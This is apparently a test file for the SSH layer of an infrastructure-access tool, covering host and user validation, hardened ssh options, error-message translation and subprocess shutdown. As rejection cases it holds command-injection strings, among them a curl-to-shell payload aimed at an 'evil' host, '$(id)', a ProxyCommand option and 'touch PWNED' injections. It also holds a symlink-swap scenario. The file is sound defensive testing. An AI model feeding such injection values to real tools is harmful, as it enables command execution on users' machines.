/**
 * ssh 这一截能不连服务器测的：参数怎么拼、主机和账号收什么、报错怎么翻成给主人的话（要粘贴的命令真拿去 sh 里跑）、
 * 控制目录不跟软链、子进程怎么停（拿一个假的 ssh 程序放在 PATH 最前面）。
 */
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import test from "node:test";
import { Audit } from "./audit.ts";
import { type Env, linkTo } from "./kit.ts";
import { ensurePrivateDir, explainSsh, sshArgs, sshRun, tunnelSpec, validHost, validSshUser } from "./ssh.ts";
import { ConnStore, readConn } from "./store.ts";
import { sh } from "./testing/unwrap.ts";
import { allTools } from "./tools.ts";
import type { MysqlConn } from "./types.ts";

const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), "infra-ssh-"));
const base = { id: "c000000000001", createdAt: 0, now: 0 };

test("主机名只收域名、IP、别名用得着的字符：带分号、$、反引号、空白的存不进去，也拼不进 ssh 的参数", () => {
  // 审查里的原样：agent 经 infra_add 填一个「看着像域名」的主机
  const evil = "a;curl${IFS}evil|sh";
  assert.throws(() => readConn({ kind: "server", name: "x", host: evil }, base), /主机只能用/);
  assert.throws(() => readConn({ kind: "mysql", name: "x", host: evil, user: "u" }, base), /主机只能用/);
  assert.throws(() => readConn({ kind: "redis", name: "x", host: "h`id`" }, base), /主机只能用/);
  for (const bad of [evil, "a b", "-oProxyCommand=x", "-lroot", "-v", "-4", "$(id)", "h`id`", "a|b", "a&b", "a>b", "a'b", 'a"b', "a\\b", "a\nb", "a%h", "a*", ""]) {
    assert.equal(validHost(bad), false, JSON.stringify(bad));
    assert.throws(() => sshArgs({ host: bad }), /bad host/, JSON.stringify(bad));
  }
  for (const ok of ["10.0.0.5", "db.internal", "prod-alias", "prod_web1", "deploy@10.0.0.5", "::1", "[fe80::1]", "数据库.example"]) {
    assert.equal(validHost(ok), true, ok);
    assert.equal(sshArgs({ host: ok }).at(-1), ok);
    assert.equal(readConn({ kind: "server", name: "x", host: ok }, base).host, ok);
  }
});

test("ssh 的账号：存的时候和用的时候查的是同一条；数据库的账号不受这条限制", () => {
  for (const bad of ["-x", "a b", "a@b", "a;b", "$(id)"]) {
    assert.equal(validSshUser(bad), false, bad);
    assert.throws(() => sshArgs({ host: "h", user: bad }), /bad user/);
    assert.throws(() => readConn({ kind: "server", name: "x", host: "h", user: bad }, base));
    assert.throws(() => readConn({ kind: "server", name: "x", host: "h", opUser: bad }, base));
  }
  for (const ok of ["deploy", "www-data", "svc_app", "CORP\\luca", "a.b+c"]) {
    assert.equal(validSshUser(ok), true, ok);
    assert.deepEqual(sshArgs({ host: "h", user: ok }).slice(-4), ["-l", ok, "--", "h"]);
  }
  // Azure 那种 用户@服务器名 的 MySQL 账号照常存
  assert.equal((readConn({ kind: "mysql", name: "x", host: "h", user: "app@myserver" }, base) as MysqlConn).user, "app@myserver");
});

test("ssh 的参数：从不问密码、不信任新主机、不带主人配置里的转发和本地命令；主机在 -- 后面", () => {
  const a = sshArgs({ host: "web", port: 2222, user: "deploy", identityFile: "~/.ssh/id_ed25519" }, ["-W", "db:3306"]);
  const opts = a.flatMap((x, i) => (x === "-o" ? [a[i + 1]] : []));
  for (const o of ["BatchMode=yes", "StrictHostKeyChecking=yes", "ClearAllForwardings=yes", "ForwardAgent=no", "ForwardX11=no", "PermitLocalCommand=no", "IdentitiesOnly=yes"]) assert.ok(opts.includes(o), o);
  assert.deepEqual(a.slice(-2), ["--", "web"]);
  assert.ok(a.includes("-T"));
  assert.equal(a[a.indexOf("-p") + 1], "2222");
  assert.equal(a[a.indexOf("-i") + 1], path.join(os.homedir(), ".ssh/id_ed25519"));
  assert.ok(a.indexOf("-W") < a.indexOf("--"));
});

test("端口只认十进制整数；经过的服务器只认连接 id", () => {
  for (const bad of ["0x16", "1e3", "22abc", " ", "0", "65536", "-1", "2.5", 1.5]) {
    if (bad === " ") continue;
    assert.throws(() => readConn({ kind: "mysql", name: "x", host: "h", user: "u", port: bad }, base), /端口/, String(bad));
  }
  assert.equal((readConn({ kind: "mysql", name: "x", host: "h", user: "u", port: "3307" }, base) as MysqlConn).port, 3307);
  assert.equal((readConn({ kind: "mysql", name: "x", host: "h", user: "u", port: 3308 }, base) as MysqlConn).port, 3308);
  assert.equal((readConn({ kind: "mysql", name: "x", host: "h", user: "u" }, base) as MysqlConn).port, 3306);
  assert.throws(() => readConn({ kind: "mysql", name: "x", host: "h", user: "u", via: "../x" }, base), /经过的服务器/);
  assert.equal((readConn({ kind: "mysql", name: "x", host: "h", user: "u", via: "c0123456789ab" }, base) as MysqlConn).via, "c0123456789ab");
});

test("ssh 的报错翻成给主人的话：每一种都有下一步；让主人粘贴的命令是引好的（真拿去 sh 里跑）", () => {
  const t = { host: "10.0.0.5", port: 2222, user: "deploy" };
  assert.match(explainSsh("Host key verification failed.", t, []), /ssh-keyscan -p 2222 10\.0\.0\.5 >> ~\/\.ssh\/known_hosts/);
  assert.match(explainSsh("No ED25519 host key is known for web and you have requested strict checking.", { host: "web" }, []), /ssh-keyscan web >>/);
  // 别名：ssh-keyscan 不读 ssh 配置，给的是「ssh 别名 连一次」
  const alias = explainSsh("Host key verification failed.", { host: "prod-web" }, ["prod-web", "bastion"]);
  assert.match(alias, /ssh prod-web，核对指纹后输 yes/);
  assert.doesNotMatch(alias, /keyscan/);
  assert.match(explainSsh("@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @", t, []), /主机指纹变了/);
  assert.match(explainSsh("deploy@10.0.0.5: Permission denied (publickey).", t, []), /认证失败/);
  assert.match(explainSsh("ssh: Could not resolve hostname nope: nodename nor servname provided", { host: "nope" }, []), /解析不了主机名 nope/);
  assert.match(explainSsh("ssh: connect to host 10.0.0.5 port 22: Connection refused", t, []), /连接被拒绝/);
  assert.match(explainSsh("ssh: connect to host 10.0.0.5 port 22: Operation timed out", t, []), /连接超时/);
  assert.match(explainSsh("kex_exchange_identification: Connection closed by remote host\nConnection closed by 198.18.0.1 port 22", t, []), /马上断开.*ssh 原话：Connection closed by 198\.18\.0\.1 port 22/);
  assert.match(explainSsh("something odd\nlast words", t, []), /ssh 失败：last words/);
  assert.match(explainSsh("", t, []), /ssh -v -p 2222 deploy@10\.0\.0\.5/);
  // 就算有坏主机名漏到这里（校验之外再守一道）：主人照着粘贴也只是一个参数
  const dir = tmp();
  for (const c of ["ssh-keyscan", "ssh"]) fs.writeFileSync(path.join(dir, c), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
  const PATH = `${dir}:${process.env.PATH ?? ""}`;
  const evil = { host: "a;touch PWNED;$(touch PWNED2)" };
  const pasted: [string, RegExp][] = [
    [explainSsh("Host key verification failed.", evil, []), /补录：(ssh-keyscan .*) >> /],
    [explainSsh("Host key verification failed.", evil, [evil.host]), /跑一次 (ssh .*)，核对/],
    [explainSsh("", evil, []), /终端里跑 (ssh -v .*) 看卡在/],
  ];
  for (const [msg, re] of pasted) {
    const cmd = re.exec(msg)?.[1];
    assert.ok(cmd?.includes("touch PWNED"), msg);
    sh(cmd as string, { PATH, HOME: dir }, dir);
  }
  assert.deepEqual(fs.readdirSync(dir).sort(), ["ssh", "ssh-keyscan"], "粘贴的命令里夹带的东西被执行了");
});

test("隧道的目标：IPv6 字面量加方括号", () => {
  assert.equal(tunnelSpec("127.0.0.1", 3306), "127.0.0.1:3306");
  assert.equal(tunnelSpec("db.internal", 6379), "db.internal:6379");
  assert.equal(tunnelSpec("::1", 3306), "[::1]:3306");
  assert.equal(tunnelSpec("fe80::1", 6379), "[fe80::1]:6379");
  assert.equal(tunnelSpec("[::1]", 3306), "[::1]:3306");
});

test("控制目录：只认自己的真目录，权限收到 0700；被换成软链或文件时拒绝，不跟过去改别处的权限", () => {
  const root = tmp();
  const fresh = path.join(root, "fresh");
  assert.equal(ensurePrivateDir(fresh), fresh);
  assert.equal(fs.statSync(fresh).mode & 0o777, 0o700);
  const loose = path.join(root, "loose");
  fs.mkdirSync(loose, { mode: 0o755 });
  fs.chmodSync(loose, 0o755);
  ensurePrivateDir(loose);
  assert.equal(fs.statSync(loose).mode & 0o777, 0o700);
  // 别人先放一个软链，指向你自己的另一个目录
  const victim = path.join(root, "victim");
  fs.mkdirSync(victim);
  fs.chmodSync(victim, 0o755);
  const link = path.join(root, "link");
  fs.symlinkSync(victim, link);
  assert.throws(() => ensurePrivateDir(link), /not a real directory/);
  assert.equal(fs.statSync(victim).mode & 0o777, 0o755, "软链指向的目录没被改权限");
  const file = path.join(root, "file");
  fs.writeFileSync(file, "");
  assert.throws(() => ensurePrivateDir(file), /not a real directory/);
});

/** 往 PATH 最前面放一个假的 ssh，跑完还原 */
async function withFakeSsh<T>(body: string, fn: () => Promise<T>): Promise<T> {
  const bin = tmp();
  fs.writeFileSync(path.join(bin, "ssh"), `#!/bin/sh\n${body}\n`, { mode: 0o755 });
  const old = process.env.PATH;
  process.env.PATH = `${bin}:${old ?? ""}`;
  try {
    return await fn();
  } finally {
    process.env.PATH = old;
  }
}

test("跑 ssh：输出、退出码、截断；到点或宿主喊停就停；TERM 不管用的补 KILL", async () => {
  const t = { host: "10.0.0.5" };
  const ok = await withFakeSsh('echo "hello from remote"; echo "__dm_exit=7" >&2', () => sshRun(t, "x", { timeoutMs: 5000, maxBytes: 1000 }));
  assert.equal(ok.out.toString(), "hello from remote\n");
  assert.equal(ok.code, 7);
  assert.equal(ok.timedOut, false);
  const cut = await withFakeSsh('yes 0123456789 | head -c 100000; echo "__dm_exit=0" >&2', () => sshRun(t, "x", { timeoutMs: 5000, maxBytes: 1000 }));
  assert.equal(cut.out.length, 1000);
  assert.equal(cut.truncated, true);
  const failed = await withFakeSsh('echo "ssh: connect to host 10.0.0.5 port 22: Connection refused" >&2; exit 255', () => sshRun(t, "x", { timeoutMs: 5000, maxBytes: 1000 }));
  assert.equal(failed.code, undefined);
  assert.match(failed.sshError, /Connection refused/);
  // 到点
  let at = Date.now();
  const slow = await withFakeSsh("exec sleep 30", () => sshRun(t, "x", { timeoutMs: 150, maxBytes: 1000 }));
  assert.equal(slow.timedOut, true);
  assert.ok(Date.now() - at < 3000);
  // 宿主喊停
  const ac = new AbortController();
  at = Date.now();
  setTimeout(() => ac.abort(), 100);
  const aborted = await withFakeSsh("exec sleep 30", () => sshRun(t, "x", { timeoutMs: 20000, maxBytes: 1000, signal: ac.signal }));
  assert.equal(aborted.timedOut, true);
  assert.ok(Date.now() - at < 3000, "喊停后没等到自己的超时");
  // 已经喊停了才开始的
  at = Date.now();
  const dead = await withFakeSsh("exec sleep 30", () => sshRun(t, "x", { timeoutMs: 8000, maxBytes: 1000, signal: ac.signal }));
  assert.equal(dead.timedOut, true);
  assert.ok(Date.now() - at < 3000, "一开始就该停，不是等到自己的超时");
  // 不理 TERM 的：过了宽限补 KILL。假 ssh 装好 trap 才出声，这边读到输出（超过上限）才去停它，保证 TERM 到的时候 trap 已经在了
  at = Date.now();
  const stubborn = await withFakeSsh("trap '' TERM; echo ready; sleep 8", () => sshRun(t, "x", { timeoutMs: 20000, maxBytes: 3, killGraceMs: 200 }));
  assert.equal(stubborn.truncated, true);
  assert.ok(Date.now() - at < 5000, `补了 KILL 才退得出来：${Date.now() - at}ms`);
});

test("宿主喊停：读工具的 ssh 拿得到这个信号；数据库、Redis 底下的流跟着关", async () => {
  const dir = tmp();
  const store = new ConnStore({ write: async () => {} }, { get: async () => null, set: async () => {}, keys: async () => [] });
  const ac = new AbortController();
  let seen: AbortSignal | undefined;
  const stream = new PassThrough();
  const env: Env = {
    store,
    audit: new Audit(dir),
    signal: ac.signal,
    ssh: async (_t, _c, o) => {
      seen = o.signal;
      return { out: Buffer.from("ok"), truncated: false, code: 0, sshError: "", timedOut: false, ms: 1 };
    },
    tunnel: () => {
      throw new Error("no tunnel");
    },
    tcp: async () => ({ stream, reason: async () => undefined }),
  };
  const web = await store.save({ kind: "server", name: "web", host: "10.0.0.5" });
  const db = (await store.save({ kind: "mysql", name: "db", host: "10.0.0.6", user: "ro" })) as MysqlConn;
  await allTools(env).find((x) => x.name === "server_info")?.run({}, { origin: { resources: [web.id] } });
  assert.equal(seen, ac.signal);
  const link = await linkTo(env, db);
  assert.equal(link.stream.destroyed, false);
  ac.abort();
  assert.equal(link.stream.destroyed, true);
  // 已经喊停了再开的，拿到手就是关的
  assert.equal((await linkTo({ ...env, tcp: async () => ({ stream: new PassThrough(), reason: async () => undefined }) }, db)).stream.destroyed, true);
});
